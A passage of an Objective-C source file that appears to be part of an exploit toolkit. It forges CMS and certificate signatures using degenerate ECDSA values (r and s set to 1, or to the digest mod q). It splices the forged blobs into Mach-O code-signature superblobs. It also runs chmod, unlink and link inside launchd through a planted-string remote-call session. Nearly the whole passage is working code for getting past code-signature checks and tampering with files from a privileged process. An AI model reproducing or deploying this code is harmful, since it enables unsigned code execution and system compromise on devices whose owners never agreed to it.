        if (KPDerReadSpan(b, total, [spkiCh[0] rangeValue].location, &algSp) &&
            KPDerReadSpan(b, total, [spkiCh[1] rangeValue].location, &bitSp)) {
            pubKeyBitStrContentLen = bitSp.contentLen;
            if (algSp.tag == 0x30) {
                NSMutableArray<NSValue *> *algCh = [NSMutableArray array];
                if (KPCollectChildSpans(b, total, algSp.contentOff, algSp.contentLen, algCh) && algCh.count >= 2) {
                    KPDerSpan cOidSp;
                    if (KPDerReadSpan(b, total, [algCh[1] rangeValue].location, &cOidSp) && cOidSp.tag == 0x06) {
                        curveOIDData = [NSData dataWithBytes:b + cOidSp.contentOff length:cOidSp.contentLen];
                    }
                }
            }
        }
    }

    static const uint8_t kEcSha1[]   = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x01 };
    static const uint8_t kEcSha224[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x01 };
    static const uint8_t kEcSha256[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02 };
    static const uint8_t kEcSha384[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x03 };
    static const uint8_t kEcSha512[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x04 };
    int hk = 0;
    if (saOIDData.length == sizeof(kEcSha1) && memcmp(saOIDData.bytes, kEcSha1, sizeof(kEcSha1)) == 0) hk = 1;
    else if (saOIDData.length == sizeof(kEcSha224) && memcmp(saOIDData.bytes, kEcSha224, sizeof(kEcSha224)) == 0) hk = 2;
    else if (saOIDData.length == sizeof(kEcSha256) && memcmp(saOIDData.bytes, kEcSha256, sizeof(kEcSha256)) == 0) hk = 3;
    else if (saOIDData.length == sizeof(kEcSha384) && memcmp(saOIDData.bytes, kEcSha384, sizeof(kEcSha384)) == 0) hk = 4;
    else if (saOIDData.length == sizeof(kEcSha512) && memcmp(saOIDData.bytes, kEcSha512, sizeof(kEcSha512)) == 0) hk = 5;

    static const uint8_t kP256Curve[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x03, 0x01, 0x07 };
    static const uint8_t kP384Curve[] = { 0x2b, 0x81, 0x04, 0x00, 0x22 };
    static const uint8_t kP521Curve[] = { 0x2b, 0x81, 0x04, 0x00, 0x23 };
    int ck = 0;
    if (curveOIDData.length == sizeof(kP256Curve) && memcmp(curveOIDData.bytes, kP256Curve, sizeof(kP256Curve)) == 0) ck = 1;
    else if (curveOIDData.length == sizeof(kP384Curve) && memcmp(curveOIDData.bytes, kP384Curve, sizeof(kP384Curve)) == 0) ck = 2;
    else if (curveOIDData.length == sizeof(kP521Curve) && memcmp(curveOIDData.bytes, kP521Curve, sizeof(kP521Curve)) == 0) ck = 3;
    else {
        size_t ptLen = pubKeyBitStrContentLen > 0 ? pubKeyBitStrContentLen - 1 : 0;
        if (ptLen == 65) ck = 1;
        else if (ptLen == 97) ck = 2;
        else if (ptLen == 133) ck = 3;
    }

    return @{
        @"tbs": [NSData dataWithBytes:b + tbsSp.tlvOff length:tbsSp.tlvLen],
        @"sigAlg": [NSData dataWithBytes:b + saSp.tlvOff length:saSp.tlvLen],
        @"issuer": [NSData dataWithBytes:b + issSp.tlvOff length:issSp.tlvLen],
        @"serial": [NSData dataWithBytes:b + serSp.tlvOff length:serSp.tlvLen],
        @"subject": [NSData dataWithBytes:b + subSp.tlvOff length:subSp.tlvLen],
        @"sigAlgOID": saOIDData ?: [NSData data],
        @"curveOID": curveOIDData ?: [NSData data],
        @"hk": @(hk),
        @"ck": @(ck),
    };
}

static BOOL KPXT4ComputeDigestForHashKind(int hashKind, NSData *data, uint8_t *digestOut, size_t *dlenOut) {
    const uint8_t *p = (const uint8_t *)data.bytes;
    CC_LONG n = (CC_LONG)data.length;
    if (hashKind == 1) { CC_SHA1(p, n, digestOut); *dlenOut = 20; return YES; }
    if (hashKind == 2) { CC_SHA224(p, n, digestOut); *dlenOut = 28; return YES; }
    if (hashKind == 3) { CC_SHA256(p, n, digestOut); *dlenOut = 32; return YES; }
    if (hashKind == 4) { CC_SHA384(p, n, digestOut); *dlenOut = 48; return YES; }
    if (hashKind == 5) { CC_SHA512(p, n, digestOut); *dlenOut = 64; return YES; }
    return NO;
}

static NSData *KPXT4CloneCertWithWindowSig(NSDictionary *ci, int issuerCurveKind, BOOL isTrig) {
    const uint8_t *q = NULL;
    size_t qlen = 0;
    if (issuerCurveKind == 1) { q = kXT4Q256; qlen = sizeof(kXT4Q256); }
    else if (issuerCurveKind == 2) { q = kXT4Q384; qlen = sizeof(kXT4Q384); }
    else if (issuerCurveKind == 3) { q = kXT4Q521; qlen = sizeof(kXT4Q521); }
    else return nil;
    int hk = [ci[@"hk"] intValue];
    if (!hk) return nil;

    NSData *intR = nil;
    if (isTrig) {
        uint8_t digest[64];
        size_t dlen = 0;
        if (!KPXT4ComputeDigestForHashKind(hk, ci[@"tbs"], digest, &dlen)) return nil;
        uint8_t zmod[66];
        memset(zmod, 0, sizeof(zmod));
        size_t takeLen = MIN(dlen, qlen);
        KPXT4DigestModQ(digest, takeLen, q, qlen, zmod);
        intR = KPXT4DerMakeBigInt(zmod, qlen);
    } else {
        uint8_t oneB = 1;
        intR = KPXT4DerMakeBigInt(&oneB, 1);
    }
    if (!intR) return nil;
    NSMutableData *rsBody = [NSMutableData dataWithData:intR];
    [rsBody appendData:intR];
    NSData *sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rsBody.bytes, rsBody.length);

    NSMutableData *bitContent = [NSMutableData dataWithLength:sigSeq.length + 1];
    uint8_t *bc = (uint8_t *)bitContent.mutableBytes;
    bc[0] = 0; // 0 unused bits
    memcpy(bc + 1, sigSeq.bytes, sigSeq.length);
    NSData *newSigVal = KPDerMakeTLV(0x03, (const uint8_t *)bitContent.bytes, bitContent.length);

    NSMutableData *certBody = [NSMutableData dataWithData:ci[@"tbs"]];
    [certBody appendData:ci[@"sigAlg"]];
    [certBody appendData:newSigVal];
    return KPDerMakeTLV(0x30, (const uint8_t *)certBody.bytes, certBody.length);
}

// Finds signer cert index via SignerInfo.sid (IssuerAndSerialNumber) and extracts SignerInfo digest OID hex
static NSInteger KPXT4FindSignerIndex(NSData *cms, NSArray<NSData *> *certs, NSInteger *outSidTag, NSString **outInfo) {
    const uint8_t *b = (const uint8_t *)cms.bytes;
    size_t total = cms.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(cms, &root, &sd)) return 0;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return 0;
    NSInteger siIdx = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        KPDerSpan sp;
        if (KPDerReadSpan(b, total, [sdCh[i] rangeValue].location, &sp) && sp.tag == 0x31) siIdx = (NSInteger)i;
    }
    if (siIdx < 0) return 0;
    KPDerSpan sisSp;
    if (!KPDerReadSpan(b, total, [sdCh[(NSUInteger)siIdx] rangeValue].location, &sisSp)) return 0;
    NSMutableArray<NSValue *> *sisCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sisSp.contentOff, sisSp.contentLen, sisCh) || sisCh.count < 1) return 0;
    KPDerSpan siSp;
    if (!KPDerReadSpan(b, total, [sisCh[0] rangeValue].location, &siSp) || siSp.tag != 0x30) return 0;
    NSMutableArray<NSValue *> *siCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, siSp.contentOff, siSp.contentLen, siCh) || siCh.count < 5) return 0;
    KPDerSpan sidSp;
    if (!KPDerReadSpan(b, total, [siCh[1] rangeValue].location, &sidSp)) return 0;
    if (outSidTag) *outSidTag = (NSInteger)sidSp.tag;

    NSString *sigAlgHex = @"(none)";
    if (siCh.count >= 5) {
        KPDerSpan sigAlgSp;
        if (KPDerReadSpan(b, total, [siCh[siCh.count >= 6 ? 4 : 4] rangeValue].location, &sigAlgSp)) {
            NSMutableArray<NSValue *> *saCh = [NSMutableArray array];
            if (KPCollectChildSpans(b, total, sigAlgSp.contentOff, sigAlgSp.contentLen, saCh) && saCh.count >= 1) {
                KPDerSpan oidSp;
                if (KPDerReadSpan(b, total, [saCh[0] rangeValue].location, &oidSp) && oidSp.tag == 0x06) {
                    sigAlgHex = KPXT4HexShort(b + oidSp.contentOff, oidSp.contentLen);
                }
            }
        }
    }
    if (outInfo) *outInfo = [NSString stringWithFormat:@"signerInfo.signatureAlgOID=%@", sigAlgHex];

    if (sidSp.tag == 0x30) {
        NSMutableArray<NSValue *> *sidCh = [NSMutableArray array];
        if (KPCollectChildSpans(b, total, sidSp.contentOff, sidSp.contentLen, sidCh) && sidCh.count >= 2) {
            KPDerSpan issSp, serSp;
            KPDerReadSpan(b, total, [sidCh[0] rangeValue].location, &issSp);
            KPDerReadSpan(b, total, [sidCh[1] rangeValue].location, &serSp);
            NSData *wantIss = [NSData dataWithBytes:b + issSp.tlvOff length:issSp.tlvLen];
            NSData *wantSer = [NSData dataWithBytes:b + serSp.tlvOff length:serSp.tlvLen];
            for (NSUInteger k = 0; k < certs.count; k++) {
                NSDictionary *ci = KPXT4ExtractCertDict(certs[k]);
                if (ci && [ci[@"issuer"] isEqualToData:wantIss] && [ci[@"serial"] isEqualToData:wantSer]) {
                    return (NSInteger)k;
                }
            }
        }
    }
    return 0;
}

#pragma mark v4 launchd link/unlink/chmod helpers (use ctx->bufBase slots only)

static BOOL KPXT4_LdChmod(KPXTLd *ctx, NSString *path, int mode, NSMutableString *ioReport) {
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, path.UTF8String, ioReport, "txm4.chmod_p")) return NO;
    uint64_t ca[2] = { paddr, (uint64_t)mode };
    uint64_t cr = 0;
    if (!KPRSessionCall(ctx->s, ctx->chmodFn, ca, 2, NULL, 0, 6000, &cr, ioReport, "txm4.chmod")) return NO;
    return KPRRetInt32(cr) == 0;
}

static BOOL KPXT4_LdUnlink(KPXTLd *ctx, NSString *path, NSMutableString *ioReport) {
    uint64_t uf = KPXT_LdFn(ctx, "unlink");
    if (!uf) return NO;
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, path.UTF8String, ioReport, "txm4.unlink_p")) return NO;
    uint64_t ua[1] = { paddr };
    uint64_t ur = 0;
    if (!KPRSessionCall(ctx->s, uf, ua, 1, NULL, 0, 6000, &ur, ioReport, "txm4.unlink")) return NO;
    return KPRRetInt32(ur) == 0;
}

static BOOL KPXT4_LdLink(KPXTLd *ctx, NSString *srcPath, NSString *dstPath, NSMutableString *ioReport) {
    uint64_t lf = KPXT_LdFn(ctx, "link");
    if (!lf) return NO;
    uint64_t pa = ctx->bufBase + 0x10000;
    uint64_t pb = ctx->bufBase + 0x11000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pa, srcPath.UTF8String, ioReport, "txm4.link_a")) return NO;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pb, dstPath.UTF8String, ioReport, "txm4.link_b")) return NO;
    uint64_t la[2] = { pa, pb };
    uint64_t lr = 0;
    if (!KPRSessionCall(ctx->s, lf, la, 2, NULL, 0, 6000, &lr, ioReport, "txm4.link")) return NO;
    return KPRRetInt32(lr) == 0;
}

#pragma mark v5 SignerInfo ECDSA variant builder (original digestAlgorithm kept -> messageDigest valid; matching ecdsa-with-SHA<digest>)

static BOOL KPXT4DigestKindForDigestOID(NSData *oidData, int *outHashKind, NSData **outSigAlgOID) {
    static const uint8_t kDSha1[]   = { 0x2b, 0x0e, 0x03, 0x02, 0x1a };
    static const uint8_t kDSha224[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x04 };
    static const uint8_t kDSha256[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01 };
    static const uint8_t kDSha384[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x02 };
    static const uint8_t kDSha512[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x03 };
    static const uint8_t kSEcSha1[]   = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x01 };
    static const uint8_t kSEcSha224[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x01 };
    static const uint8_t kSEcSha256[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02 };
    static const uint8_t kSEcSha384[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x03 };
    static const uint8_t kSEcSha512[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x04 };

    const uint8_t *p = (const uint8_t *)oidData.bytes;
    size_t n = oidData.length;
    if (n == sizeof(kDSha1) && memcmp(p, kDSha1, n) == 0) {
        *outHashKind = 1; *outSigAlgOID = [NSData dataWithBytes:kSEcSha1 length:sizeof(kSEcSha1)]; return YES;
    }
    if (n == sizeof(kDSha224) && memcmp(p, kDSha224, n) == 0) {
        *outHashKind = 2; *outSigAlgOID = [NSData dataWithBytes:kSEcSha224 length:sizeof(kSEcSha224)]; return YES;
    }
    if (n == sizeof(kDSha256) && memcmp(p, kDSha256, n) == 0) {
        *outHashKind = 3; *outSigAlgOID = [NSData dataWithBytes:kSEcSha256 length:sizeof(kSEcSha256)]; return YES;
    }
    if (n == sizeof(kDSha384) && memcmp(p, kDSha384, n) == 0) {
        *outHashKind = 4; *outSigAlgOID = [NSData dataWithBytes:kSEcSha384 length:sizeof(kSEcSha384)]; return YES;
    }
    if (n == sizeof(kDSha512) && memcmp(p, kDSha512, n) == 0) {
        *outHashKind = 5; *outSigAlgOID = [NSData dataWithBytes:kSEcSha512 length:sizeof(kSEcSha512)]; return YES;
    }
    return NO;
}

static uint32_t KPXT6BE32(const uint8_t *p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

static void KPXT6WriteBE32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v >> 24);
    p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8);
    p[3] = (uint8_t)v;
}

static uint32_t KPXT6LE32(const uint8_t *p) {
    uint32_t v = 0;
    memcpy(&v, p, 4);
    return v;
}

static uint64_t KPXT6BE64(const uint8_t *p) {
    return ((uint64_t)KPXT6BE32(p) << 32) | (uint64_t)KPXT6BE32(p + 4);
}

static BOOL KPXT6LocateMachoCS(NSData *macho, uint32_t *outDataOffAbs, uint32_t *outDataSize, uint32_t *outLCCmdFileOff) {
    if (!macho || macho.length < 32) return NO;
    const uint8_t *b = (const uint8_t *)macho.bytes;
    size_t total = macho.length;
    uint64_t sliceOff = 0;

    if (KPXT6LE32(b) == 0xfeedfacf) {
        sliceOff = 0;
    } else if (b[0] == 0xca && b[1] == 0xfe && b[2] == 0xba && (b[3] == 0xbe || b[3] == 0xbf)) {
        BOOL is64 = (b[3] == 0xbf);
        uint32_t nfat = KPXT6BE32(b + 8);
        size_t stride = is64 ? 32 : 20;
        if (nfat == 0 || nfat > 64) return NO;
        if (8 + (uint64_t)nfat * stride > total) return NO;
        BOOL found = NO;
        for (uint32_t i = 0; i < nfat; i++) {
            const uint8_t *ap = b + 8 + (size_t)i * stride;
            uint32_t cput = KPXT6BE32(ap);
            if (cput == 0x0100000c) {
                uint64_t off = is64 ? KPXT6BE64(ap + 8) : (uint64_t)KPXT6BE32(ap + 8);
                uint64_t sz = is64 ? KPXT6BE64(ap + 16) : (uint64_t)KPXT6BE32(ap + 12);
                if (off + sz > total || sz < 32) return NO;
                sliceOff = off;
                found = YES;
                break;
            }
        }
        if (!found) return NO;
    } else {
        return NO;
    }

    if (sliceOff + 32 > total) return NO;
    const uint8_t *mb = b + sliceOff;
    if (KPXT6LE32(mb) != 0xfeedfacf) return NO;
    uint32_t ncmds = KPXT6LE32(mb + 16);
    if (ncmds == 0 || ncmds > 4096) return NO;
    uint64_t cmdOff = sliceOff + 32;
    for (uint32_t i = 0; i < ncmds; i++) {
        if (cmdOff + 8 > total) return NO;
        uint32_t cmd = KPXT6LE32(b + cmdOff);
        uint32_t cmdsize = KPXT6LE32(b + cmdOff + 4);
        if (cmdsize < 8 || cmdOff + cmdsize > total) return NO;
        if (cmd == 0x1d) {
            if (cmdsize < 16) return NO;
            uint32_t dataoff = KPXT6LE32(b + cmdOff + 8);
            uint32_t datasize = KPXT6LE32(b + cmdOff + 12);
            uint64_t absOff = sliceOff + (uint64_t)dataoff;
            if (datasize < 16 || absOff + datasize > total) return NO;
            if (outDataOffAbs) *outDataOffAbs = (uint32_t)absOff;
            if (outDataSize) *outDataSize = datasize;
            if (outLCCmdFileOff) *outLCCmdFileOff = (uint32_t)cmdOff;
            return YES;
        }
        cmdOff += cmdsize;
    }
    return NO;
}

static BOOL KPXT6ParseSuperblob(NSData *sb, NSArray<NSNumber *> **outTypes, NSArray<NSData *> **outBlobs) {
    if (!sb || sb.length < 12) return NO;
    const uint8_t *b = (const uint8_t *)sb.bytes;
    size_t n = sb.length;
    if (KPXT6BE32(b) != 0xfade0cc0) return NO;
    uint32_t count = KPXT6BE32(b + 8);
    if (count == 0 || count > 512) return NO;
    if (12 + (uint64_t)count * 8 > n) return NO;

    NSMutableArray<NSNumber *> *types = [NSMutableArray arrayWithCapacity:count];
    NSMutableArray<NSData *> *blobs = [NSMutableArray arrayWithCapacity:count];
    for (uint32_t i = 0; i < count; i++) {
        const uint8_t *ep = b + 12 + (size_t)i * 8;
        uint32_t type = KPXT6BE32(ep);
        uint32_t off = KPXT6BE32(ep + 4);
        if ((uint64_t)off + 8 > n) return NO;
        uint32_t blen = KPXT6BE32(b + off + 4);
        if (blen < 8 || (uint64_t)off + blen > n) return NO;
        [types addObject:@(type)];
        [blobs addObject:[NSData dataWithBytes:b + off length:blen]];
    }
    if (outTypes) *outTypes = types;
    if (outBlobs) *outBlobs = blobs;
    return YES;
}

static NSData *KPXT6MakeBlobWrapper(NSData *cmsPayload) {
    if (!cmsPayload || cmsPayload.length == 0) return nil;
    uint64_t total = 8 + (uint64_t)cmsPayload.length;
    if (total > UINT32_MAX) return nil;
    NSMutableData *d = [NSMutableData dataWithLength:total];
    uint8_t *p = (uint8_t *)d.mutableBytes;
    KPXT6WriteBE32(p, 0xfade0b01);
    KPXT6WriteBE32(p + 4, (uint32_t)total);
    memcpy(p + 8, cmsPayload.bytes, cmsPayload.length);
    return d;
}

static NSData *KPXT6RebuildSuperblobReplacingSlot(NSData *origSB, uint32_t slotType, NSData *newBlob) {
    NSArray<NSNumber *> *types = nil;
    NSArray<NSData *> *blobs = nil;
    if (!KPXT6ParseSuperblob(origSB, &types, &blobs) || !newBlob.length) return nil;
    if (types.count != blobs.count || types.count == 0) return nil;

    NSMutableArray<NSNumber *> *outTypes = [NSMutableArray array];
    NSMutableArray<NSData *> *outBlobs = [NSMutableArray array];
    BOOL replaced = NO;
    for (NSUInteger i = 0; i < types.count; i++) {
        uint32_t t = [types[i] unsignedIntValue];
        [outTypes addObject:types[i]];
        if (t == slotType && !replaced) {
            [outBlobs addObject:newBlob];
            replaced = YES;
        } else {
            [outBlobs addObject:blobs[i]];
        }
    }
    if (!replaced) {
        [outTypes addObject:@(slotType)];
        [outBlobs addObject:newBlob];
    }

    NSUInteger count = outBlobs.count;
    uint64_t cur = 12 + (uint64_t)count * 8;
    cur = (cur + 7) & ~7ULL;
    uint64_t *offs = (uint64_t *)calloc(count, sizeof(uint64_t));
    if (!offs) return nil;
    for (NSUInteger i = 0; i < count; i++) {
        offs[i] = cur;
        NSData *bl = outBlobs[i];
        cur += bl.length;
        cur = (cur + 7) & ~7ULL;
        if (cur > 64ULL * 1024 * 1024) {
            free(offs);
            return nil;
        }
    }
    uint64_t totalLen = cur;
    NSMutableData *out = [NSMutableData dataWithLength:(NSUInteger)totalLen];
    uint8_t *p = (uint8_t *)out.mutableBytes;
    KPXT6WriteBE32(p, 0xfade0cc0);
    KPXT6WriteBE32(p + 4, (uint32_t)totalLen);
    KPXT6WriteBE32(p + 8, (uint32_t)count);
    for (NSUInteger i = 0; i < count; i++) {
        KPXT6WriteBE32(p + 12 + i * 8, [outTypes[i] unsignedIntValue]);
        KPXT6WriteBE32(p + 12 + i * 8 + 4, (uint32_t)offs[i]);
        NSData *bl = outBlobs[i];
        if (bl.length) memcpy(p + offs[i], bl.bytes, bl.length);
    }
    free(offs);
    return out;
}

static NSData *KPXT6BuildECSignerCMS(NSData *origCMS, NSData *signerCertDER, NSArray<NSData *> *middleCerts,
                                    BOOL appendOrigCerts, int zMode, NSData *contentForZ1, BOOL isTrig) {
    NSDictionary *scd = KPXT4ExtractCertDict(signerCertDER);
    if (!scd) return nil;
    NSMutableArray<NSData *> *origG = nil;
    NSData *eContent = nil;
    if (!KPXTExtractGenuineCertsAndUUID(origCMS, &origG, nil, &eContent)) return nil;
    if (!origG) origG = [NSMutableArray array];

    const uint8_t *b = (const uint8_t *)origCMS.bytes;
    size_t total = origCMS.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(origCMS, &root, &sd)) return nil;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return nil;

    NSInteger siIdx = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, [sdCh[i] rangeValue].location, &sp) || sp.tag != 0x31) continue;
        NSMutableArray<NSValue *> *ch = [NSMutableArray array];
        if (!KPCollectChildSpans(b, total, sp.contentOff, sp.contentLen, ch) || ch.count == 0) continue;
        KPDerSpan ch0;
        if (!KPDerReadSpan(b, total, [ch[0] rangeValue].location, &ch0) || ch0.tag != 0x30) continue;
        NSMutableArray<NSValue *> *ch0c = [NSMutableArray array];
        if (!KPCollectChildSpans(b, total, ch0.contentOff, ch0.contentLen, ch0c) || ch0c.count == 0) continue;
        KPDerSpan ch00;
        if (!KPDerReadSpan(b, total, [ch0c[0] rangeValue].location, &ch00) || ch00.tag != 0x02) continue;
        siIdx = (NSInteger)i;
    }
    if (siIdx < 0) return nil;

    NSRange sisR = [sdCh[(NSUInteger)siIdx] rangeValue];
    KPDerSpan sisSp;
    if (!KPDerReadSpan(b, total, sisR.location, &sisSp)) return nil;
    NSMutableArray<NSValue *> *sisCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sisSp.contentOff, sisSp.contentLen, sisCh) || sisCh.count == 0) return nil;
    KPDerSpan siSp;
    if (!KPDerReadSpan(b, total, [sisCh[0] rangeValue].location, &siSp) || siSp.tag != 0x30) return nil;
    NSMutableArray<NSValue *> *siCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, siSp.contentOff, siSp.contentLen, siCh) || siCh.count < 5) return nil;

    KPDerSpan verSp, digSp;
    if (!KPDerReadSpan(b, total, [siCh[0] rangeValue].location, &verSp) || verSp.tag != 0x02) return nil;
    if (!KPDerReadSpan(b, total, [siCh[2] rangeValue].location, &digSp) || digSp.tag != 0x30) return nil;
    NSData *verTLV = [NSData dataWithBytes:b + verSp.tlvOff length:verSp.tlvLen];
    NSMutableArray<NSValue *> *digCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, digSp.contentOff, digSp.contentLen, digCh) || digCh.count == 0) return nil;
    KPDerSpan digOidSp;
    if (!KPDerReadSpan(b, total, [digCh[0] rangeValue].location, &digOidSp) || digOidSp.tag != 0x06) return nil;
    NSData *digOIDData = [NSData dataWithBytes:b + digOidSp.contentOff length:digOidSp.contentLen];
    NSData *origDigAlgTLV = [NSData dataWithBytes:b + digSp.tlvOff length:digSp.tlvLen];

    int hashKind = 0;
    NSData *sigAlgOIDBytes = nil;
    if (!KPXT4DigestKindForDigestOID(digOIDData, &hashKind, &sigAlgOIDBytes)) return nil;

    NSData *sigAlgOidTLV = KPDerMakeTLV(0x06, (const uint8_t *)sigAlgOIDBytes.bytes, sigAlgOIDBytes.length);
    NSData *sigAlgTLV = KPDerMakeTLV(0x30, (const uint8_t *)sigAlgOidTLV.bytes, sigAlgOidTLV.length);

    NSRange r3 = [siCh[3] rangeValue];
    KPDerSpan sp3;
    if (!KPDerReadSpan(b, total, r3.location, &sp3)) return nil;
    NSData *signedAttrsTLV = nil;
    NSData *signedAttrsSet = nil;
    if (sp3.tag == 0xa0) {
        signedAttrsTLV = [NSData dataWithBytes:b + sp3.tlvOff length:sp3.tlvLen];
        signedAttrsSet = KPDerMakeTLV(0x31, b + sp3.contentOff, sp3.contentLen);
    }

    NSData *intR = nil;
    if (isTrig) {
        NSData *toHash = nil;
        if (zMode == 0) {
            toHash = signedAttrsSet ?: (eContent.length ? eContent : contentForZ1);
        } else {
            toHash = contentForZ1.length ? contentForZ1 : (eContent.length ? eContent : signedAttrsSet);
        }
        if (!toHash) return nil;
        uint8_t digest[64];
        size_t dlen = 0;
        if (!KPXT4ComputeDigestForHashKind(hashKind, toHash, digest, &dlen)) return nil;
        size_t takeLen = MIN(dlen, (size_t)32);
        uint8_t zmod[32];
        KPXT4DigestModQ(digest, takeLen, kXT4Q256, sizeof(kXT4Q256), zmod);
        intR = KPXT4DerMakeBigInt(zmod, 32);
    } else {
        uint8_t oneB = 1;
        intR = KPXT4DerMakeBigInt(&oneB, 1);
    }
    if (!intR) return nil;
    NSMutableData *rsBody = [NSMutableData dataWithData:intR];
    [rsBody appendData:intR];
    NSData *sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rsBody.bytes, rsBody.length);
    NSData *sigOctet = KPDerMakeTLV(0x04, (const uint8_t *)sigSeq.bytes, sigSeq.length);

    NSData *issTLV = scd[@"issuer"];
    NSData *serTLV = scd[@"serial"];
    NSMutableData *sidBody = [NSMutableData dataWithData:issTLV];
    [sidBody appendData:serTLV];
    NSData *newSID = KPDerMakeTLV(0x30, (const uint8_t *)sidBody.bytes, sidBody.length);

    NSMutableData *siBody = [NSMutableData data];
    [siBody appendData:verTLV];
    [siBody appendData:newSID];
    [siBody appendData:origDigAlgTLV];
    if (signedAttrsTLV) [siBody appendData:signedAttrsTLV];
    [siBody appendData:sigAlgTLV];
    [siBody appendData:sigOctet];
    NSData *newSI = KPDerMakeTLV(0x30, (const uint8_t *)siBody.bytes, siBody.length);
    NSData *newSignerInfos = KPDerMakeTLV(0x31, (const uint8_t *)newSI.bytes, newSI.length);

    NSMutableArray<NSData *> *certList = [NSMutableArray array];
    [certList addObject:signerCertDER];
    if (middleCerts.count) [certList addObjectsFromArray:middleCerts];
    if (appendOrigCerts) [certList addObjectsFromArray:origG];
    NSMutableData *certsBody = [NSMutableData data];
    for (NSData *c in certList) [certsBody appendData:c];
    NSData *certsA0 = KPDerMakeTLV(0xa0, (const uint8_t *)certsBody.bytes, certsBody.length);

    NSMutableData *sdBody = [NSMutableData data];
    BOOL replacedCerts = NO;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        NSRange r = [sdCh[i] rangeValue];
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !replacedCerts) {
            [sdBody appendData:certsA0];
            replacedCerts = YES;
        } else if ((NSInteger)i == siIdx) {
            if (!replacedCerts) {
                [sdBody appendData:certsA0];
                replacedCerts = YES;
            }
            [sdBody appendData:newSignerInfos];
        } else {
            [sdBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!replacedCerts) [sdBody appendData:certsA0];
    NSData *newSD = KPDerMakeTLV(0x30, (const uint8_t *)sdBody.bytes, sdBody.length);
    NSData *newA0 = KPDerMakeTLV(0xa0, (const uint8_t *)newSD.bytes, newSD.length);

    NSMutableArray<NSValue *> *rootCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, root.contentOff, root.contentLen, rootCh)) return nil;
    NSMutableData *ciBody = [NSMutableData data];
    BOOL ciReplaced = NO;
    for (NSValue *v in rootCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !ciReplaced) {
            [ciBody appendData:newA0];
            ciReplaced = YES;
        } else {
            [ciBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!ciReplaced) [ciBody appendData:newA0];
    return KPDerMakeTLV(0x30, (const uint8_t *)ciBody.bytes, ciBody.length);
}

static NSData *KPXT6PatchMachoCSRegion(NSData *origMacho, NSData *newSB, uint32_t dataOffAbs, uint32_t dataSize, BOOL *okOut) {
    if (okOut) *okOut = NO;
    if (!origMacho || !newSB || newSB.length > dataSize) return nil;
    if ((uint64_t)dataOffAbs + dataSize > origMacho.length) return nil;
    NSMutableData *m = [origMacho mutableCopy];
    if (newSB.length) memcpy((uint8_t *)m.mutableBytes + dataOffAbs, newSB.bytes, newSB.length);
    size_t padLen = dataSize - newSB.length;
    if (padLen) memset((uint8_t *)m.mutableBytes + dataOffAbs + newSB.length, 0, padLen);
    if (okOut) *okOut = YES;
    return m;
}

static NSString *KPXT6SelfCheckECMS(NSData *cms, NSData *wantSignerCert, NSUInteger expectedCertCount, NSData **outEContent) {
    (void)wantSignerCert;
    NSMutableArray<NSData *> *g = nil;
    NSData *ec = nil;
    if (!cms.length || !KPXTExtractGenuineCertsAndUUID(cms, &g, nil, &ec)) {
        return @"parse-back failed";
    }
    if (g.count != expectedCertCount) {
        return [NSString stringWithFormat:@"cert count %lu != %lu", (unsigned long)g.count, (unsigned long)expectedCertCount];
    }
    NSInteger sidTag = 0;
    NSInteger idx = KPXT4FindSignerIndex(cms, g, &sidTag, nil);
